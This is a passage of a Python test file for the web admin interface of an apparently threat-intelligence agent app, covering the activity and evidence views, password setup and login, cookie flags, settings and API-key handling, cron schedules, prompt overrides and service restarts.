    write_trace(
        traces,
        trace_id="newer",
        request="Hello",
        mode="chat",
        thread_id="b",
        started_at=started + timedelta(minutes=5),
    )
    stored = evidence.save(
        "8.8.8.8",
        {"provider": "result"},
        thread_id="a",
        now=started + timedelta(seconds=2),
    )

    async def visit(client: httpx.AsyncClient) -> tuple[Any, Any]:
        every = (await client.get("/api/activity")).json()
        one = (await client.get("/api/activity?conversation=a")).json()
        return every, one

    every, one = _visit(tmp_path, _model("unused"), visit, evidence=evidence)

    assert [run["trace_id"] for run in every["runs"]] == ["newer", "older"]
    assert [run["evidence_id"] for run in every["runs"]] == [None, stored.report_id]
    assert [run["trace_id"] for run in one["runs"]] == ["older"]
    assert one["newest"] is not None


def test_a_run_opens_with_its_steps_prompt_and_evidence(tmp_path: Path) -> None:
    """The steps nest, the prompt is the one sent, and evidence opens whole."""
    traces = tmp_path / "phoenix.db"
    evidence = ThreatReportStore(tmp_path / "evidence", 30)
    write_trace(
        traces,
        trace_id="run",
        request="Check 8.8.8.8",
        started_at=datetime.now(UTC),
        system_prompt="You are ORIS.",
    )
    stored = evidence.save("8.8.8.8", {"provider": "result"}, thread_id="a")

    async def visit(client: httpx.AsyncClient) -> tuple[Any, Any, int]:
        run = (await client.get("/api/activity/run")).json()
        report = (await client.get(f"/api/evidence/{stored.report_id}")).json()
        gone = await client.get("/api/evidence/ffffff")
        return run, report, gone.status_code

    run, report, gone = _visit(tmp_path, _model("unused"), visit, evidence=evidence)

    assert [(step["name"], step["depth"]) for step in run["steps"]] == [
        ("LangGraph", 0),
        ("threat_intel", 1),
        ("ChatOpenAI", 2),
    ]
    assert run["prompts"] == [{"step": "ChatOpenAI", "content": "You are ORIS."}]
    assert report["evidence"] == {"provider": "result"}
    assert gone == 404


def test_services_report_their_state_and_what_is_next(tmp_path: Path) -> None:
    """A service never installed says so, rather than looking merely stopped."""
    write_trace(
        tmp_path / "phoenix.db",
        trace_id="run",
        request="Hi",
        started_at=datetime(2026, 12, 1, tzinfo=UTC),
    )

    site = _runs_site(tmp_path) | {"phoenix_url": "http://127.0.0.1:6006"}
    answer = _get(tmp_path, "/api/services", site).json()

    assert answer["scheduler"]["state"] == "not installed"
    assert answer["scheduler"]["next_job"]["id"] == "good-job"
    assert answer["phoenix"]["state"] == "not installed"
    assert answer["phoenix"]["newest_trace"].startswith("2026-12-01")
    assert answer["phoenix"]["address"] == "http://127.0.0.1:6006"


def test_before_a_password_exists_every_page_leads_to_setup(tmp_path: Path) -> None:
    async def visit(client: httpx.AsyncClient) -> tuple[httpx.Response, ...]:
        return (
            await client.get("/runs"),
            await client.get("/api/runs"),
            await client.get("/login"),
        )

    page, data, login_page = _visit(
        tmp_path,
        _model("unused"),
        visit,
        log_in=False,
        login=WebLogin(tmp_path / "web-login.json"),
    )

    assert (page.status_code, page.headers["location"]) == (303, "/setup")
    assert data.status_code == 401
    assert (login_page.status_code, login_page.headers["location"]) == (303, "/setup")


def test_setting_the_first_password_logs_you_in_and_closes_setup(
    tmp_path: Path,
) -> None:
    async def visit(client: httpx.AsyncClient) -> tuple[int, int, int, httpx.Response]:
        first = await client.post("/api/setup", json={"password": PASSWORD})
        runs = await client.get("/api/runs")
        second = await client.post("/api/setup", json={"password": "another horse"})
        setup_page = await client.get("/setup")
        return first.status_code, runs.status_code, second.status_code, setup_page

    first, runs, second, setup_page = _visit(
        tmp_path,
        _model("unused"),
        visit,
        log_in=False,
        login=WebLogin(tmp_path / "web-login.json"),
    )

    assert (first, runs, second) == (200, 200, 409)
    assert (setup_page.status_code, setup_page.headers["location"]) == (303, "/login")


def test_a_wrong_password_leaves_the_site_locked(tmp_path: Path) -> None:
    async def visit(client: httpx.AsyncClient) -> tuple[int, int]:
        wrong = await client.post("/api/login", json={"password": "wrong horse"})
        runs = await client.get("/api/runs")
        return wrong.status_code, runs.status_code

    assert _visit(tmp_path, _model("unused"), visit, log_in=False) == (401, 401)


def test_logging_out_locks_the_site_again(tmp_path: Path) -> None:
    async def visit(client: httpx.AsyncClient) -> tuple[int, int, int]:
        before = await client.get("/api/runs")
        await client.post("/api/logout")
        after = await client.get("/api/runs")
        page = await client.get("/runs")
        return before.status_code, after.status_code, page.status_code

    assert _visit(tmp_path, _model("unused"), visit) == (200, 401, 303)


def test_the_login_cookie_is_https_only_and_lasts_thirty_days(tmp_path: Path) -> None:
    async def visit(client: httpx.AsyncClient) -> str:
        answer = await client.post("/api/login", json={"password": PASSWORD})
        return answer.headers["set-cookie"]

    cookie = _visit(tmp_path, _model("unused"), visit, log_in=False)

    assert "Max-Age=2592000" in cookie
    assert "secure" in cookie.lower()
    assert "samesite=lax" in cookie.lower()


def test_the_settings_page_shows_every_setting_but_the_api_key(tmp_path: Path) -> None:
    async def visit(client: httpx.AsyncClient) -> Any:
        return (await client.get("/api/settings")).json()

    shown = _visit(tmp_path, _model("unused"), visit)

    assert shown["values"]["local_llm_model"] == "model-a"
    assert "local_llm_api_key" not in shown["values"]
    assert "original-key" not in json.dumps(shown)
    assert "checkpoint_database_path" in shown["storage"]
    assert "checkpoint_database_path" not in shown["values"]
    assert shown["restart_needed"] is False


def test_a_saved_setting_reaches_the_file_and_asks_for_a_restart(
    tmp_path: Path,
) -> None:
    """A blank key field keeps the key; the change is applied only on restart."""

    async def visit(client: httpx.AsyncClient) -> tuple[Any, Any]:
        saved = await client.post(
            "/api/settings",
            json={"values": {"local_llm_model": "model-b", "net_razor_enabled": False}},
        )
        return saved.json(), (await client.get("/api/settings")).json()

    saved, shown = _visit(tmp_path, _model("unused"), visit)

    stored = load_settings(tmp_path / "settings.json")
    assert stored.local_llm_model == "model-b"
    assert stored.net_razor_enabled is False
    assert stored.local_llm_api_key.get_secret_value() == "original-key"
    assert saved["restart_needed"] is True
    assert shown["restart_needed"] is True


def test_a_new_api_key_replaces_the_old_one(tmp_path: Path) -> None:
    async def visit(client: httpx.AsyncClient) -> int:
        answer = await client.post(
            "/api/settings", json={"values": {}, "api_key": "rotated-key"}
        )
        return answer.status_code

    assert _visit(tmp_path, _model("unused"), visit) == 200
    stored = load_settings(tmp_path / "settings.json")
    assert stored.local_llm_api_key.get_secret_value() == "rotated-key"


def test_a_wrong_setting_is_named_and_nothing_is_saved(tmp_path: Path) -> None:
    async def visit(client: httpx.AsyncClient) -> httpx.Response:
        return await client.post(
            "/api/settings",
            json={
                "values": {"local_llm_model": "model-b", "local_llm_timeout_seconds": 0}
            },
        )

    answer = _visit(tmp_path, _model("unused"), visit)

    assert answer.status_code == 400
    assert [problem["setting"] for problem in answer.json()["errors"]] == [
        "local_llm_timeout_seconds"
    ]
    assert load_settings(tmp_path / "settings.json") == SITE_SETTINGS


def test_the_next_runs_are_in_the_schedule_time_zone(tmp_path: Path) -> None:
    """The cron box shows when a job will fire, or why it never will."""

    async def visit(client: httpx.AsyncClient) -> list[httpx.Response]:
        return [
            await client.get(
                "/api/schedules/next-runs",
                params={"cron": cron, "timezone": "America/Detroit"},
            )
            for cron in ("0 3-6 * * *", "every morning")
        ]

    good, bad = _visit(tmp_path, _model("unused"), visit)

    runs = [datetime.fromisoformat(run) for run in good.json()["runs"]]
    assert len(runs) == 3
    assert all(
        run.utcoffset() in (timedelta(hours=-5), timedelta(hours=-4)) for run in runs
    )
    assert runs == sorted(runs)
    assert bad.status_code == 400
    assert "Wrong number of fields" in bad.json()["error"]


def test_a_schedule_saved_from_the_page_reaches_the_file(tmp_path: Path) -> None:
    """The Schedules page saves through the Settings save, as one section."""
    schedule = SCHEDULE.model_dump(mode="json")
    schedule["jobs"].append(
        {
            "id": "daily-community",
            "enabled": True,
            "cron": "0 1 * * *",
            "task": "community_research",
            "terms": ["LangGraph"],
        }
    )

    async def visit(client: httpx.AsyncClient) -> int:
        answer = await client.post(
            "/api/settings", json={"values": {"schedule": schedule}}
        )
        return answer.status_code

    assert _visit(tmp_path, _model("unused"), visit) == 200
    stored = load_settings(tmp_path / "settings.json")
    assert stored.schedule.model_dump(mode="json") == schedule


def test_a_bad_job_is_named_by_its_place_and_nothing_is_saved(tmp_path: Path) -> None:
    """The page sends the whole schedule, so a problem has to say where it is."""
    schedule = SCHEDULE.model_dump(mode="json")
    schedule["jobs"][1]["cron"] = "every morning"

    async def visit(client: httpx.AsyncClient) -> httpx.Response:
        return await client.post(
            "/api/settings", json={"values": {"schedule": schedule}}
        )

    answer = _visit(tmp_path, _model("unused"), visit)

    assert answer.status_code == 400
    [problem] = answer.json()["errors"]
    assert problem["setting"] == "schedule"
    assert problem["problem"].startswith("jobs → 1 → web_research → cron:")
    assert load_settings(tmp_path / "settings.json") == SITE_SETTINGS


def test_only_edited_prompts_are_stored(tmp_path: Path) -> None:
    """Text equal to the shipped prompt is forgotten, which is how Reset works."""
    routing = system_prompt("routing") + "\nPrefer Research for news."

    async def visit(client: httpx.AsyncClient) -> tuple[Any, Any]:
        saved = await client.post(
            "/api/prompts",
            json={
                "prompts": {
                    "routing": routing,
                    "direct_chat": system_prompt("direct_chat"),
                }
            },
        )
        return saved.json(), (await client.get("/api/prompts")).json()

    saved, shown = _visit(tmp_path, _model("unused"), visit)

    assert load_settings(tmp_path / "settings.json").prompts == {"routing": routing}
    assert saved == {"edited": ["routing"], "restart_needed": True}
    by_name = {prompt["name"]: prompt for prompt in shown["prompts"]}
    assert by_name["routing"]["text"] == routing
    assert by_name["direct_chat"]["text"] == by_name["direct_chat"]["default"]


def test_an_empty_or_unknown_prompt_is_refused(tmp_path: Path) -> None:
    async def visit(client: httpx.AsyncClient) -> list[int]:
        return [
            (await client.post("/api/prompts", json={"prompts": body})).status_code
            for body in ({"routing": "  "}, {"made_up": "Text."})
        ]

    assert _visit(tmp_path, _model("unused"), visit) == [400, 400]
    assert load_settings(tmp_path / "settings.json") == SITE_SETTINGS


def test_storage_paths_cannot_be_changed_from_the_page(tmp_path: Path) -> None:
    """A wrong one could stop the site that would be used to fix it."""

    async def visit(client: httpx.AsyncClient) -> int:
        answer = await client.post(
            "/api/settings",
            json={"values": {"checkpoint_database_path": "/tmp/elsewhere.sqlite"}},
        )
        return answer.status_code

    assert _visit(tmp_path, _model("unused"), visit) == 400
    assert load_settings(tmp_path / "settings.json") == SITE_SETTINGS


def test_the_model_list_comes_from_the_configured_server(tmp_path: Path) -> None:
    asked: list[str] = []

    async def models(settings: Settings) -> list[str]:
        asked.append(str(settings.local_llm_base_url))
        return ["model-a", "model-b"]

    async def visit(client: httpx.AsyncClient) -> Any:
        return (await client.get("/api/settings/models")).json()

    assert _visit(tmp_path, _model("unused"), visit, list_models=models) == {
        "models": ["model-a", "model-b"]
    }
    assert asked == ["http://llm.test/v1"]


def test_restart_restarts_the_scheduler_and_then_the_site(tmp_path: Path) -> None:
    restarted: list[str] = []

    async def visit(client: httpx.AsyncClient) -> int:
        return (await client.post("/api/settings/restart")).status_code

    status = _visit(tmp_path, _model("unused"), visit, restart_service=restarted.append)

    assert status == 200
    assert restarted == ["scheduler", "web"]
